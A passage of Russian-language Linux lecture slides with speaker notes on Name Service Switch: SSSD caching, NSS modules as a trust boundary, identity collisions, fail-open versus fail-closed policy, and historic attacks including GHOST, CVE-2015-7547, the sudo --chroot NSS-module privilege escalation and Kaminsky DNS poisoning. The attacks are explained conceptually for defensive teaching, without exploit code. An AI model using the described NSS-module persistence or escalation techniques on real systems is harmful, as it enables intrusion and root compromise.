- **деградация без отказа**: перегруженный сервер каталога или DNS не даёт UNAVAIL – он даёт тайм-ауты и хвостовые задержки;
- **повторы резолвера**: `timeout`/`attempts` в <Man p="resolv.conf(5)" /> умножаются на число серверов.

</div>
<div>

**Кеши – на каждом уровне:**

<div class="t-table text-xs mt-1">

| Уровень | Кеширует |
|---|---|
| SSSD | записи каталога; офлайн-режим; быстрый mmap-кеш в `/var/lib/sss/mc` |
| systemd-resolved | ответы DNS (с учётом TTL) |
| <Man p="nscd(8)" /> | ответы libc-баз; в Ubuntu не ставится по умолчанию – роль занял SSSD |
| приложения | собственные кеши (и собственные резолверы!) |

</div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs mt-2">
Кеш ускоряет и повышает живучесть системы, но <b>повышает риск использования старых данных 
и усложняет диагностику</b>: недавние изменения данных в службе каталога попадают в 
кеш спустя некоторое время.
</div>

</div>
</div>

<Refs ids="glibc-manual-nss man-resolvconf man-nscd sssd-docs" />

<!--
Цена абстракции. Диспетчер добавляет микроскопически мало; важны свойства источников.
files – локальное чтение; dns и sss – сеть со всеми её режимами отказа. Синхронность –
архитектурное свойство интерфейса: getpwnam не вернётся, пока источник не ответит или
не истечёт тайм-аут, поэтому зависший каталог означает зависшие приложения (это
регулярно проявляется как «sudo думает 25 секунд» при недоступном DNS). Четыре фактора
слева – типовые причины медленных поисков; отдельно подчеркнём отрицательные: именно
их чаще всего генерируют автоматика и опечатки, и именно они проходят список до конца.
Ответ инженерии – кеширование, но слоёное: SSSD (включая быстрый mmap-кеш, который
читается модулем даже без демона – увидим в демо), resolved со своим DNS-кешем,
исторический nscd (в современных Ubuntu не используется по умолчанию), и поверх всего –
кеши самих приложений, включая программы с собственными резолверами (Go-бинарники,
браузеры), которые вообще могут ходить мимо NSS. Следствие для диагностики в амбер-боксе:
смотреть нужно полный путь.
-->

---

# Демо 13: кеш `sss` отвечает и при остановленной службе

<div class="grid grid-cols-[1.25fr_1fr] gap-4 mt-1 items-start">
<div>

<TerminalCapture src="captures/13-nss-sssd.txt" section="Кеш sss в действии" title="demo 13 · быстрый кеш /var/lib/sss/mc" fontSize="0.5rem">
  <TCallout :line="3" :col="3" :span="19" :n="1" />
  <TCallout :line="5" :col="1" :span="4" :n="2" />
  <TCallout :line="8" :col="1" :span="30" :n="3" />
  <TCallout :line="11" :col="1" :span="1" :n="4" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> демон SSSD остановлен…</div>
<div><span class="co-ball">2</span> …а <code>dave</code> по-прежнему находится: <code>libnss_sss</code> читает <b>mmap-кеш</b> напрямую, без демона</div>
<div><span class="co-ball">3</span> файлы кеша: <code>passwd</code>, <code>group</code>, <code>initgroups</code></div>
<div><span class="co-ball">4</span> кеш очищен – только теперь источник даёт UNAVAIL и запись «пропала»</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> кеш – часть контракта живучести: машина переживает отказ службы 
каталога. Обратная сторона – устаревание: изменения в каталоге доходят с задержкой.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/13-nss-sssd.sh</code>.
</SrcRef>

<!--
Кеш из таблицы предыдущего слайда – вживую, и сразу самый неожиданный его слой. У SSSD
их два: основной кеш в базе демона (/var/lib/sss/db, отдаёт ответчик nss) и быстрый
mmap-кеш (/var/lib/sss/mc), который модуль libnss_sss отображает в память и читает
БЕЗ обращения к демону. Поэтому остановка SSSD не делает источник недоступным: п. 2 –
запись dave продолжает находиться. Только удалив файлы кеша (на учебной ВМ;
штатный инструмент – sss_cache), получаем честный UNAVAIL и «исчезновение» записи.
Цена такого поведения: пока жив кеш, изменения и блокировки в
каталоге сюда не доехали. Важная граница: кешируются идентификационные данные; офлайн-
аутентификация по кешированным аутентификаторам – отдельный механизм с отдельной
настройкой (cache_credentials) и отдельными рисками – лекция 3.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="6" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

---

# Граница доверия: модуль NSS исполняется в каждом процессе

<div>

Модуль NSS – **код, исполняемый** в адресном пространстве **вызывающего процесса** (раздел 6.2) – в том числе привилегированного: `sshd`, `sudo`, `cron` также используют `getpwnam`.

</div>

<div class="grid grid-cols-2 gap-4 mt-2 items-start">
<div>

**Угрозы:**

- запись в `/etc/nsswitch.conf` или подмена `libnss_*.so.2` = исполнение кода **в каждом процессе** – готовый механизм закрепления (persistence);
- аналогично для `sssd.conf` и прочей конфигурации источников;
- вредоносный модуль видит память и полномочия процесса.

</div>
<div>

**Меры защиты:**

- модули – только из доверенных пакетов; неиспользуемые – удалить;
- контроль целостности (<a href="https://aide.github.io/" target="_blank" rel="noreferrer">AIDE</a>) – как для `/etc/passwd`;
- `nsswitch.conf` и каталоги модулей пишет только root;
- обновления резолвера – приоритетные (слайд об атаках);
- setuid-программы: загрузчик игнорирует `LD_LIBRARY_PATH`, но **системный** каталог модулей – общая точка доверия.

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Границы доверия NSS шире, чем кажутся:</b> ответ источника влияет на то,
<b>куда соединится</b> программа (базы <code>hosts</code>) и <b>кем будет считаться</b>
субъект (базы <code>passwd</code>/<code>group</code>). Неверный или навязанный ответ – не «ошибка поиска»,
а смещение точки принятия решений безопасности.
</div>

<Refs ids="glibc-manual-nss man-nsswitch" />

<!--
Раздел безопасности открываем с архитектурного факта 6.2: NSS – код в чужих процессах.
Это не плагин одного приложения, а слой ВСЕХ приложений, включая работающие с
привилегиями. Отсюда ценность nsswitch.conf и каталога модулей для атакующего: одна
строка конфигурации – и его библиотека исполняется везде; известный приём закрепления
в системе. Защита симметрична угрозе: доверенные источники пакетов, минимизация
модулей, права и контроль целостности на конфигурацию – ровно как мы защищали
/etc/passwd, плюс дисциплина обновлений (уязвимость в резолвере – уязвимость всех
программ сразу, увидим на слайде об атаках). Оговорка про setuid: загрузчик в
«безопасном режиме» игнорирует переменные окружения вроде LD_LIBRARY_PATH, так что
подсунуть модуль через окружение нельзя – но системный каталог модулей остаётся общей
точкой доверия. Амбер-бокс расширяет картину: NSS стоит на границах, где решается,
куда подключаться и кто есть кто, – компрометация ответа смещает сами решения
безопасности, а не только «ломает поиск».
-->

---

# Коллизии идентичностей: одно имя – два источника

<div>

Локальная запись и запись из службы каталогов могут носить **одно имя** с **разными UID** –
или один UID при разных именах. Какой субъект «победит», определяет порядок опроса источников.

</div>

<div class="grid grid-cols-[1.1fr_1fr] gap-4 mt-2 items-start">
<div>

При `passwd: files sss`:

- поиск по **имени**: побеждает локальная запись – каталожный тёзка невидим;
- поиск по **UID** (например, `ls -l`): тоже идёт по списку – владелец файла может «переименоваться» при смене политики;
- `useradd`/`groupadd` проверяют занятость имени **через NSS**: каталожное имя блокирует создание локального.

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Риск:</b> совпадение имени локальной и каталожной записи – это два субъекта с
разными полномочиями под одним опознавателем: давая доступ «пользователю
dave», администратор не контролирует, которому из двух назначаются права.
</div>

<div class="p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs mt-3">
<b>Политика пространств имён:</b> разделить диапазоны UID/GID (локальные – до 10000,
каталожные – выше), запретить совпадения имён организационно, проверять коллизии в
<b>обе стороны</b>: <code>getent passwd имя</code> и <code>getent passwd UID</code>.
</div>

</div>
</div>

<Refs ids="man-nsswitch sssd-docs man-useradd" />

<!--
Класс проблем, не существовавший в мире одних файлов: источников стало несколько, и
пространства имён могут пересечься. Сценарии: подрядчик завёл локального dave на
сервере, затем организация подключила AD с доменным dave – теперь на этом сервере
«dave» означает другого субъекта, чем на остальных; или наоборот – локальный UID 5000
исторически занят, а каталог раздаёт свои UID с 5000 – и ls -l подписывает файлы
чужим именем. Порядок источников детерминирует победителя (files первым – локальная
запись затмевает каталожную), но затмение – не решение: второй субъект никуда не
делся. Отметим и наблюдение из демо 13: утилиты управления записями проверяют
занятость имени через NSS (getpwnam/getgrnam) – сценарий демо на время создания локальной
группы developers оставляет в базе group только files, – то есть каталог «бронирует» имена и для локального
администрирования. Лечится дисциплиной: непересекающиеся диапазоны идентификаторов
(вспомните UID_MIN/UID_MAX из раздела 4.2 и min_id/max_id в sssd.conf), запрет
дубликатов имён, и регулярная проверка коллизий в обе стороны – по имени и по числу.
-->

---

# Отказ источника: fail-open или fail-closed – выбор политики

<div>

Что делать, когда источник **не ответил**? Оба ответа законны – но выбор должен
быть **сознательным**:

</div>

<div class="grid grid-cols-2 gap-4 mt-2 items-start">
<div>

<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
<b>Fail-open (умолчание NSS):</b> UNAVAIL → continue – поиск уходит к следующему
источнику.
<div class="mt-1">
<b>+</b> живучесть: машина работает при отказе каталога/резолвера;<br>
<b>−</b> ответ даёт источник с <b>другими гарантиями</b>: запасной DNS-путь может
не проверять DNSSEC и игнорировать split-DNS, «запасные» учётные данные – быть
устаревшими.
</div>
</div>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Fail-closed:</b> <code>[UNAVAIL=return]</code> – при отказе источника поиск прерывается.
<div class="mt-1">
<b>+</b> никакой деградации гарантий «втихую»;<br>
<b>−</b> отказ инфраструктуры превращается в отказ в обслуживании – вплоть до
невозможности входа администратора.
</div>
</div>

</div>
</div>

<div class="mt-3 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Практический компромисс</b> для учётных баз: <code>files</code> – первым и
безусловно (локальные аварийные записи работают всегда, вспомните подвох демо 13);
строгость – на уровне авторитетных источников (<code>resolve [!UNAVAIL=return]</code>);
обязательно проверять каждое правило настроенной политики заранее.
</div>

<div class="mt-2 text-xs">
NSS предоставляет достаточно <b>грубые и невыразительные</b> механизмы (четыре статуса, три действия),
а также не решает задачи авторизации и управления полноценной политикой доверия – это прерогатива 
SSSD и PAM (лекция 3).
</div>

<Refs ids="man-nsswitch glibc-manual-nss sssd-docs" />

<!--
Обобщение линии, начатой демо 12 (источник недоступен) и демо 13 (ловушка). Поведение
при отказе – не данность, а политика. Fail-open – умолчание NSS и правильный выбор
для живучести, но с оговоркой о гарантиях: два источника одной базы – это два разных
контура доверия, и тихий переход на запасной меняет свойства ответа (классический
пример – VPN с внутренним DNS: отказ resolved не должен уводить корпоративные имена
на публичный резолвер). Fail-closed честнее к гарантиям, но оплачивается доступностью –
и ловушка из демо 13 показала, как неаккуратная строгость отрезает аварийный вход.
Компромисс в teal-боксе – распространённая практика: локальные файлы вне подозрений и
первыми, строгость точечно там, где источник объявлен авторитетным, и обязательные
учения отказа. Последний абзац удерживает масштаб: NSS – диспетчер с грубыми рычагами;
просить от него полноценную политику доверия не нужно – для неё есть источники и PAM.
-->

---

# Примеры реальных атак на NSS

<div>

Резолвер и парсеры NSS – часть libc, то есть **каждого** процесса; их входные данные
(ответы DNS, записи источников) часто **контролирует противник**.

</div>

<div class="t-table text-xs mt-2">

| Атака | Механизм |
|---|---|
| **GHOST** ·<br/><Cve c="CVE-2015-0235" /> | переполнение буфера в `__nss_hostname_digits_dots()` (<Man p="gethostbyname(3)" />): длинное «имя узла» перезаписывает память; эксплуатировалось удалённо в почтовом сервере Exim. Ошибка исправлена в glibc 2.18 (2013) – но дистрибутивы годами использовали старые версии |
| <Cve c="CVE-2015-7547" /> | переполнение буфера в <Man p="getaddrinfo(3)" /> при разборе **ответа DNS** длиннее 2048 байт (парные запросы A/AAAA): вредоносный DNS-сервер или перехват трафика → выполнение кода в любом приложении, резолвящем имена (обнаружено Google и Red Hat, 2016) |
| Закладка-модуль NSS ·<br/><Cve c="CVE-2025-32463" /> | строка в `nsswitch.conf` + библиотека `libnss_*.so.2` = исполнение кода в каждом процессе (предыдущий слайд). Пример 2025 г.: sudo до 1.9.17p1 с опцией `--chroot` читал `nsswitch.conf` из каталога **пользователя** и загружал его NSS-модуль с правами root (каталог CISA KEV: эксплуатируется). Обнаружение закладки – контроль целостности конфигурации и каталогов модулей |
| Навязывание ответа ·<br/><Cve c="CVE-2008-1447" /> | подмена `/etc/hosts`, отравление DNS-кеша, ложный сервер каталога без TLS: жертва соединяется с узлом противника или «видит» чужие учётные данные. Атака Камински (2008): 16-битный идентификатор DNS-запроса подбирается перебором, ложный ответ кешируется – экстренно патчились **все** резолверы |

</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод раздела:</b> NSS – удачная абстракция с 30-летней историей: интерфейс
пережил смену эпох от файлов до облачных каталогов. Но это <b>инфраструктура
доверия</b>: её конфигурация, модули и источники требуют той же дисциплины защиты,
что и сами учётные базы.
</div>

<Refs ids="qualys-ghost google-cve-2015-7547 sudo-chroot cert-kaminsky man-gethostbyname man-getaddrinfo" />

<!--
Завершаем раздел конкретикой. Общая черта первых двух строк: уязвим код libc, который
исполняется в каждом процессе и разбирает данные, пришедшие от противника. GHOST
(Qualys, январь 2015) – переполнение в служебной функции пути gethostbyname: четыре или восемь
байт перезаписи хватило для удалённой эксплуатации через Exim; поучительна хронология –
баг починили в 2.18 ещё в 2013-м, но «стабильные» дистрибутивы несли уязвимую libc
годами: обновление резолвера – не рутина, а приоритет. CVE-2015-7547 (Google/Red Hat,
2016) – стековое переполнение в getaddrinfo при разборе DNS-ответа свыше 2048 байт;
триггер – обычный резолвинг имени, атакующему достаточно управлять DNS-сервером или
трафиком; уязвимы были ssh, sudo, curl – всё, что резолвит имена. Третья строка –
свойство архитектуры, которое мы повторяем как сценарий закрепления, – и 2025 год дал
ему громкую иллюстрацию: в sudo до 1.9.17p1 опция --chroot запускала инициализацию NSS
уже внутри каталога, подконтрольного пользователю, поэтому обычный пользователь
подкладывал собственные nsswitch.conf и NSS-библиотеку и получал root (CVE-2025-32463,
Stratascale; внесена в каталог эксплуатируемых уязвимостей CISA KEV – применялась в
реальных атаках). Урок предыдущего слайда дословно: строка конфигурации NSS равна
исполнению кода. Четвёртая – атаки на данные, а не код: от школьной подмены hosts до
ложного LDAP без TLS (вспомните лабораторную оговорку в 6.4); исторический масштаб
показала атака Камински (CVE-2008-1447): слабость самого протокола DNS – 16-битный
идентификатор транзакции – позволяла отравлять кеш любого резолвера, и летом 2008-го
производители патчились координированно (рандомизация порта источника; системное
решение – DNSSEC). Финальный вывод собирает раздел 6: абстракция удалась –
интерфейс раздела 5 не менялся 30 лет при полной смене источников; но NSS – часть
доверенной вычислительной базы, и к его файлам, модулям и каналам применима вся
дисциплина лекции; аутентификацию же он честно оставляет PAM – переходим к источникам.
-->

---
layout: section
---

# Источники

---
routeAlias: refs
---

# Источники

<SourcesList class="mt-4" :to="30" />

<div class="text-xs opacity-70 mt-3">
Нумерация сквозная для всей лекции; ссылки «[n]» внизу слайдов ведут сюда и подсвечивают
источник. Точные версии и особенности системы – локальные man-страницы Ubuntu Server 26.04.
</div>

---
routeAlias: refs2
refsFrom: 31
---

# Источники (продолжение)

<SourcesList class="mt-4" :from="31" :to="60" />

---
routeAlias: refs3
refsFrom: 61
---

# Источники (окончание)

<SourcesList class="mt-4" :from="61" />
